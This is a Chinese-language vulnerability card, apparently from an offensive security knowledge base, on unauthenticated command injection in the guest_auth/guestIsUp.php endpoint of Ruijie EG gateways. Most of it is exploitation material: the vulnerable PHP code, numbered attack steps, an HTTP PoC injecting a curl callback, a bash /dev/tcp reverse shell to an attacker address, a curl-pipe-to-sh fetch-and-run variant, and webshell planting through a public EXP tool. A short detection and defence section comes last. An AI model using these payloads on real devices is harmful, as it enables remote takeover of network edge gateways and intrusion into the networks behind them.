---
id: iot-ruijie-eg-guest-auth-guestisup-ip-command-injection
title: 锐捷网关系列 guest_auth/guestIsUp.php ip 参数拼接 app_auth_hook.elf：未授权命令注入通杀 GetShell
type: scenario
domain: iot
path: iot
technique: unauthenticated-command-injection-shell-metachar
tags:
- iot
- ruijie
- gateway
- command-injection
- unauth
- php
- exec
- webshell
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V951
  verified_at: '2026-11-18T04:40:58+08:00'
  notes: 已对照原文与2张图核对：图02 固件 guestIsUp.php 源码与卡内原理一致（$userip=@$_POST['ip'] 判空后直接拼 /sbin/app_auth_hook.elf -f，exec 执行，strstr(out[0],'status:1') 回 true）；图01 EgGateWayGetShell 反编译源确认 targetController=/guest_auth/guestIsUp.php、postAttack/checkShell 及向 /guest_auth/<name>.php 写 webshell 的流程；PoC mac=1&ip=127.0.0.1|curl xxx.dnslog.cn 与原文一致。dedup_review 核对：与 iot-ruijie-rg-eg-login-webmaster-device-cli-command-injection 为不同入口（login.php username/password→webmaster）与不同 sink（app_auth_hook.elf -f ip→exec），非同一条链，force 保留成立；dup-scan.json 无本卡 pair。『该接口无需登录』为按 EXP 直连 POST 与 guest_auth 语义的推断，原文未显式说明认证要求。原文未给受影响版本区间，未设 affected_versions；未复现（原文称反弹 shell 成功但无截图）。
url: /docs/iot/iot-ruijie-eg-guest-auth-guestisup-ip-command-injection/
draft: false
kb_aliases:
- 锐捷网关通杀 GetShell
- guestIsUp.php 命令注入
- app_auth_hook.elf -f 注入
- EgGateWayGetShell
- 锐捷 EG 访客认证 RCE
---

## 一句话结论

锐捷网关系列的访客认证接口 `/guest_auth/guestIsUp.php` 从 POST 取 `ip`、`mac` 两个参数，把 `ip` 未经任何过滤直接拼进设备命令 `/sbin/app_auth_hook.elf -f <ip>` 并交给 PHP `exec()` 执行；该接口无需登录，提交 `mac=1&ip=127.0.0.1|curl xxx.dnslog.cn` 即可追加任意 shell 命令，实现未授权命令执行，可反弹 shell，也可借该 RCE 在 `/guest_auth/` 目录写入 PHP webshell。

## 原理

- 漏洞入口源码（反编译/固件中的 `guestIsUp.php` 核心逻辑）：
  ```php
  $userip  = @$_POST['ip'];
  $usermac = @$_POST['mac'];
  if (!$userip || !$usermac) { exit; }
  /* 判断该用户是否已经放行 */
  $cmd = '/sbin/app_auth_hook.elf -f ' . $userip;
  $res = exec($cmd, $out, $status);
  if (strstr($out[0], "status:1")) { echo 'true'; }
  ```
- `$userip` 只是判空后被字符串拼接进命令行，没有 `escapeshellarg`/`escapeshellcmd`、没有 IP 格式校验；PHP `exec()` 经 `/bin/sh -c` 解释命令，因此 `|`、`;`、`&&`、反引号、`$()` 等 shell 元字符都能截断原命令并追加新命令。
- 该文件位于 `guest_auth`（访客认证）路径下，属于面向访客/未认证用户的功能，访问不需要管理员登录，所以是前台无条件命令执行。
- 命令执行后能否回连取决于设备出网；验证用 DNSLog 最简单。得到命令执行后可以反弹 shell，也可以把 PHP 代码作为命令参数，通过重定向 `>`/`echo` 写入 Web 目录（EXP 工具的做法是在 `/guest_auth/<name>.php` 写入 webshell，再访问执行）。
- 网关是网络边界设备，控制后可读取配置、内网横向，危害面大于普通 Web 应用。

## 触发条件

1. 目标为集成该 `guest_auth` 组件的锐捷网关系列设备（文章称该系列通杀，EG 网关 EXP 可通用）。
2. `/guest_auth/guestIsUp.php` 可从攻击者网络访问，且设备允许对 guest 接口发起请求。
3. 设备可出网（反弹 shell/DNSLog 验证）或 Web 目录可由 Web 进程写入（webshell 落地）。
4. 未修复该拼接问题（ip 未做 IP 白名单或参数化调用）。

## 利用步骤

1. 向 `POST /guest_auth/guestIsUp.php` 发送 `mac=1&ip=127.0.0.1|curl xxx.dnslog.cn`，在 DNSLog 平台看到回连即命令执行成立。
2. 反弹 shell：把 `ip` 改为 `127.0.0.1|bash -c 'bash -i >& /dev/tcp/<attacker-ip>/<port> 0>&1'`（按 form-urlencoded 编码特殊字符），在攻击机监听。
3. 或使用公开 EXP（EgGateWayGetShell）：对目标列表逐个 POST，把命令/webshell 内容作为 `ip` 参数载荷，成功后向 `/guest_auth/<随机名>.php` 写入 PHP webshell。
4. 访问写入的 webshell 执行命令，进一步读取网关配置、做内网横向。

## PoC

```http
POST /guest_auth/guestIsUp.php HTTP/1.1
Host: 192.168.10.1
Content-Type: application/x-www-form-urlencoded

mac=1&ip=127.0.0.1|curl xxx.dnslog.cn
```

反弹 shell 变体（发送前对 `|`、空格、`&` 等做 URL 编码）：

```text
mac=1&ip=127.0.0.1|bash -c "bash -i >& /dev/tcp/192.168.10.2/4444 0>&1"
```

命令注入成立的判定：DNSLog 收到来自目标设备的解析请求；或监听端收到反弹 shell。

## 变体与关联

- 同厂商 RG-EG 系列登录接口 `POST /login.php` 把 `username`/`password` 拼进 `webmaster` 设备 CLI 命令、用 `?` 分隔追加命令，是同一产品的另一处命令注入（入口与汇聚函数不同）。
- 同族手法：任何把请求参数拼进 `exec/system/shell_exec` 的网关诊断/访客认证/Ping 接口；`|`、`;`、`$()`、反引号都可作为命令分隔。
- 若命令执行受长度限制，可分段 echo 写入 webshell；也可用 `curl <attacker>/x.sh|sh` 一步拉取执行。

## 检测与防御

- 代码层：对 `ip` 做严格 IPv4/IPv6 解析（如 `filter_var($ip, FILTER_VALIDATE_IP)`），并用不经过 shell 的参数化方式调用设备程序（如 `proc_open`/`escapeshellarg`）。
- 接口层：禁用/删除未使用的 guest 认证调试接口，限制访问来源网段，要求认证。
- 流量侧：监控 `/guest_auth/guestIsUp.php` 请求中 `ip` 字段出现 `|`、`;`、`&`、`$(`、反引号等 shell 元字符；监控设备向外部 IP 发起的 `curl`/`/dev/tcp` 连接与异常 DNS 查询。
- 设备侧：升级到修复版本，最小化出网权限，Web 目录禁止 PHP 落地执行。
